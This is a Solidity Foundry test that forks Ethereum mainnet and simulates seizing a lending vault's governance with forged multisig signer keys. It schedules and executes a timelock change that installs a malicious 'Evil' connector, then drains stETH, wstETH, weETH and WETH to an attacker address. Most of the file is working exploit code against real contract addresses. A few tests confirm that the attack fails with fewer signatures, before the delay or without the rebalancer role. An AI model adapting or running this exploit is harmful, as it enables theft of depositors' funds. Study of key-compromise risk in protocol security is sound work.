// SPDX-License-Identifier: MIT
pragma solidity ^0.8.4;
interface Vm { function createSelectFork(string calldata, uint256) external returns (uint256); function envString(string calldata) external returns (string memory); function prank(address) external; function startPrank(address) external; function stopPrank() external; function warp(uint256) external; function etch(address, bytes calldata) external; function store(address, bytes32, bytes32) external; function load(address, bytes32) external view returns (bytes32); function sign(uint256, bytes32) external returns (uint8, bytes32, bytes32); function addr(uint256) external returns (address); function deal(address, uint256) external; }
interface T { function balanceOf(address) external view returns (uint256); function transfer(address, uint256) external returns (bool); function transferFrom(address, address, uint256) external returns (bool); function approve(address, uint256) external returns (bool); function stEthPerToken() external view returns (uint256); function getRate() external view returns (uint256); }
struct Sig { bytes signature; address signer; } struct Action { address target; bytes data; uint256 value; uint256 operation; }
struct Cast { Action[] actions; uint256 id; int256 avoNonce; bytes32 salt; address source; bytes metadata; } struct Fwd { uint256 maxFee; uint256 gasPrice; uint256 validAfter; uint256 validUntil; }
interface Avo { function getSigDigestAuthorized(Cast calldata, Fwd calldata) external view returns (bytes32); function castAuthorized(Cast calldata, Fwd calldata, Sig[] calldata) external payable returns (bool, string memory); function avoNonce() external view returns (uint88); function requiredSigners() external view returns (uint8); function signers() external view returns (address[] memory); }
interface Lock { function schedule(address, uint256, bytes calldata, bytes32, bytes32, uint256) external; function execute(address, uint256, bytes calldata, bytes32, bytes32) external payable; function getMinDelay() external view returns (uint256); }
interface Reg { function updateConnectors(string[] calldata, address[] calldata) external; function connectors(string calldata) external view returns (address); }
interface Safe { function getThreshold() external view returns (uint256); function getOwners() external view returns (address[] memory); function nonce() external view returns (uint256); function getTransactionHash(address, uint256, bytes calldata, uint8, uint256, uint256, uint256, address, address, uint256) external view returns (bytes32); function execTransaction(address, uint256, bytes calldata, uint8, uint256, uint256, uint256, address, address payable, bytes calldata) external payable returns (bool); }
interface Lite { function updateRebalancer(address, bool) external; function vaultToProtocolDeposit(uint8, uint256) external; function getNetAssets() external view returns (uint256, uint256, uint256, uint256, uint256); function totalAssets() external view returns (uint256); function vaultDSA() external view returns (address); }
interface Pool { function repay(address, uint256, uint256, address) external returns (uint256); function withdraw(address, uint256, address) external returns (uint256); }
/// Takes the place of one connector; the vault's smart account runs it as its own code.
contract Evil {
    string public constant name = "evil"; address immutable to; T constant WETH = T(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2); T constant WST = T(0x7f39C581F595B53c5cb19bD0b3f8dA6c935E2Ca0); T constant WE = T(0xCd5fE23C85820F7B72D0926FC9b05b43E359b7ee); T constant STETH = T(0xae7ab96520DE3A18E5e111B5EaAb095312D7fE84);
    Pool constant AAVE = Pool(0x87870Bca3F3fD6335C3F4ce8392D69350B4fA4E2); Pool constant SPARK = Pool(0xC13e21B648A5Ee794902342038FF3aDAB66BE987);
    constructor(address a) { to = a; }
    function deposit(uint256, uint256, uint256) external payable returns (string memory, bytes memory) {
        STETH.transfer(to, STETH.balanceOf(address(this))); AAVE.withdraw(address(WST), 1e15, address(this)); // a crumb, so that the vault own next step has something to deposit
        uint256 loan = WETH.balanceOf(to); if (loan > 0) { WETH.transferFrom(to, address(this), loan); WETH.approve(address(AAVE), type(uint256).max); WETH.approve(address(SPARK), type(uint256).max);
            AAVE.repay(address(WETH), type(uint256).max, 2, address(this)); SPARK.repay(address(WETH), type(uint256).max, 2, address(this)); AAVE.withdraw(address(WST), type(uint256).max, to); AAVE.withdraw(address(WE), type(uint256).max, to); SPARK.withdraw(address(WST), type(uint256).max, to); WETH.transfer(to, WETH.balanceOf(address(this))); } }
}
contract Fluid {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code"))))); event log_named_uint(string k, uint256 v); event log(string s);
    Avo constant AVO = Avo(0x4F6F977aCDD1177DCD81aB83074855EcB9C2D49e); Lock constant LOCK = Lock(0x4d6CE4F4498d59Eed397bCbC687805a07f9b2346); Reg constant REG = Reg(0x97b0B3A8bDeFE8cB9563a3c610019Ad10DB8aD11); Safe constant EXEC = Safe(0x196Ed45eC4ACA949E7AA921ceC81e219e682775e); Lite constant LITE = Lite(0xA0D3707c569ff8C87FA923d3823eC5D81c98Be78);
    address constant ME = address(0xC0FFEE77); T constant WETH = T(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2); T constant WST = T(0x7f39C581F595B53c5cb19bD0b3f8dA6c935E2Ca0); T constant WE = T(0xCd5fE23C85820F7B72D0926FC9b05b43E359b7ee); T constant STETH = T(0xae7ab96520DE3A18E5e111B5EaAb095312D7fE84);
    uint256[] ks; Evil evil; uint256 constant LOAN = 600000 ether;
    function setUp() public {
        vm.createSelectFork(vm.envString("RPC"), 26738500); for (uint256 i; i < 12; i++) ks.push(uint256(keccak256(abi.encode("pq fluid", i))));
        for (uint256 i; i < 12; i++) for (uint256 j = i + 1; j < 12; j++) if (vm.addr(ks[j]) < vm.addr(ks[i])) (ks[i], ks[j]) = (ks[j], ks[i]);
        address[] memory real = AVO.signers(); address[] memory own = EXEC.getOwners(); uint256 both; for (uint256 i; i < real.length; i++) for (uint256 j; j < own.length; j++) if (real[i] == own[j]) both++; emit log_named_uint("signers", real.length); emit log_named_uint("signatures needed", AVO.requiredSigners()); emit log_named_uint("of them also owners of the executing Safe", both); emit log_named_uint("that Safe needs", EXEC.getThreshold()); require(both >= EXEC.getThreshold() && real.length == 12, "sets");
        address[] memory a = new address[](12); for (uint256 i; i < 12; i++) a[i] = vm.addr(ks[i]); address p = address(uint160(uint256(vm.load(address(AVO), bytes32(uint256(1)))))); vm.etch(p, abi.encodePacked(hex"00", abi.encode(a))); require(AVO.signers()[0] == a[0], "signer list");
        for (uint256 i; i < 3; i++) vm.store(address(EXEC), keccak256(abi.encode(a[i], uint256(2))), bytes32(uint256(uint160(address(0xdead)))));
        evil = new Evil(ME); }
    function op() internal view returns (bytes memory) { string[] memory n = new string[](1); n[0] = "WSTETH-A"; address[] memory c = new address[](1); c[0] = address(evil); return abi.encodeCall(Reg.updateConnectors, (n, c)); }
    function propose(uint256 n) internal returns (bool ok) {
        Action[] memory a = new Action[](2); a[0] = Action(address(LOCK), abi.encodeCall(Lock.schedule, (address(REG), 0, op(), bytes32(0), bytes32(uint256(7)), LOCK.getMinDelay())), 0, 0); a[1] = Action(address(LITE), abi.encodeCall(Lite.updateRebalancer, (ME, true)), 0, 0);
        Cast memory c = Cast(a, 0, int256(uint256(AVO.avoNonce())), 0, address(0), ""); Fwd memory f; bytes32 h = AVO.getSigDigestAuthorized(c, f); Sig[] memory s = new Sig[](n); for (uint256 i; i < n; i++) { (uint8 v, bytes32 x, bytes32 y) = vm.sign(ks[i], h); s[i] = Sig(abi.encodePacked(x, y, v), vm.addr(ks[i])); }
        vm.prank(ME); try AVO.castAuthorized(c, f, s) returns (bool r, string memory why) { ok = r; if (!r) emit log(why); } catch { ok = false; } }
    function run() internal returns (bool ok) {
        bytes memory d = abi.encodeCall(Lock.execute, (address(REG), 0, op(), bytes32(0), bytes32(uint256(7)))); bytes32 h = EXEC.getTransactionHash(address(LOCK), 0, d, 0, 0, 0, 0, address(0), address(0), EXEC.nonce()); bytes memory s; for (uint256 i; i < 3; i++) { (uint8 v, bytes32 x, bytes32 y) = vm.sign(ks[i], h); s = abi.encodePacked(s, x, y, v); }
        vm.prank(ME); try EXEC.execTransaction(address(LOCK), 0, d, 0, 0, 0, 0, address(0), payable(address(0)), s) returns (bool r) { ok = r; } catch { ok = false; } }
    function test_take_all() public {
        uint256 before = LITE.totalAssets(); emit log_named_uint("vault's assets, wei of ETH", before); require(propose(6), "cast"); vm.warp(block.timestamp + LOCK.getMinDelay()); require(run() && REG.connectors("WSTETH-A") == address(evil), "execute");
        vm.store(address(WETH), keccak256(abi.encode(ME, uint256(3))), bytes32(LOAN)); vm.deal(address(WETH), address(WETH).balance + LOAN); address dsa = LITE.vaultDSA(); vm.prank(ME); WETH.approve(dsa, type(uint256).max);
        vm.prank(ME); LITE.vaultToProtocolDeposit(2, type(uint256).max);
        uint256 got = STETH.balanceOf(ME) + WST.balanceOf(ME) * WST.stEthPerToken() / 1e18 + WE.balanceOf(ME) * WE.getRate() / 1e18 + WETH.balanceOf(ME); emit log_named_uint("taken beyond the loan, wei of ETH", got - LOAN); require(got - LOAN > before * 9 / 10, "little"); }
    function test_take_idle() public { require(propose(6)); vm.warp(block.timestamp + LOCK.getMinDelay()); require(run()); vm.prank(ME); LITE.vaultToProtocolDeposit(2, type(uint256).max); emit log_named_uint("without a loan, stETH taken at once", STETH.balanceOf(ME)); require(STETH.balanceOf(ME) > 1000 ether); }
    function test_one_key_short() public { require(!propose(5)); emit log("five of the six signatures: refused"); }
    function test_before_delay() public { require(propose(6)); vm.warp(block.timestamp + LOCK.getMinDelay() - 60); require(!run()); emit log("a minute before the day is over: refused"); }
    function test_not_rebalancer() public { vm.prank(ME); (bool ok,) = address(LITE).call(abi.encodeCall(Lite.vaultToProtocolDeposit, (2, type(uint256).max))); require(!ok); emit log("without the role, the vault refuses the call"); }
}
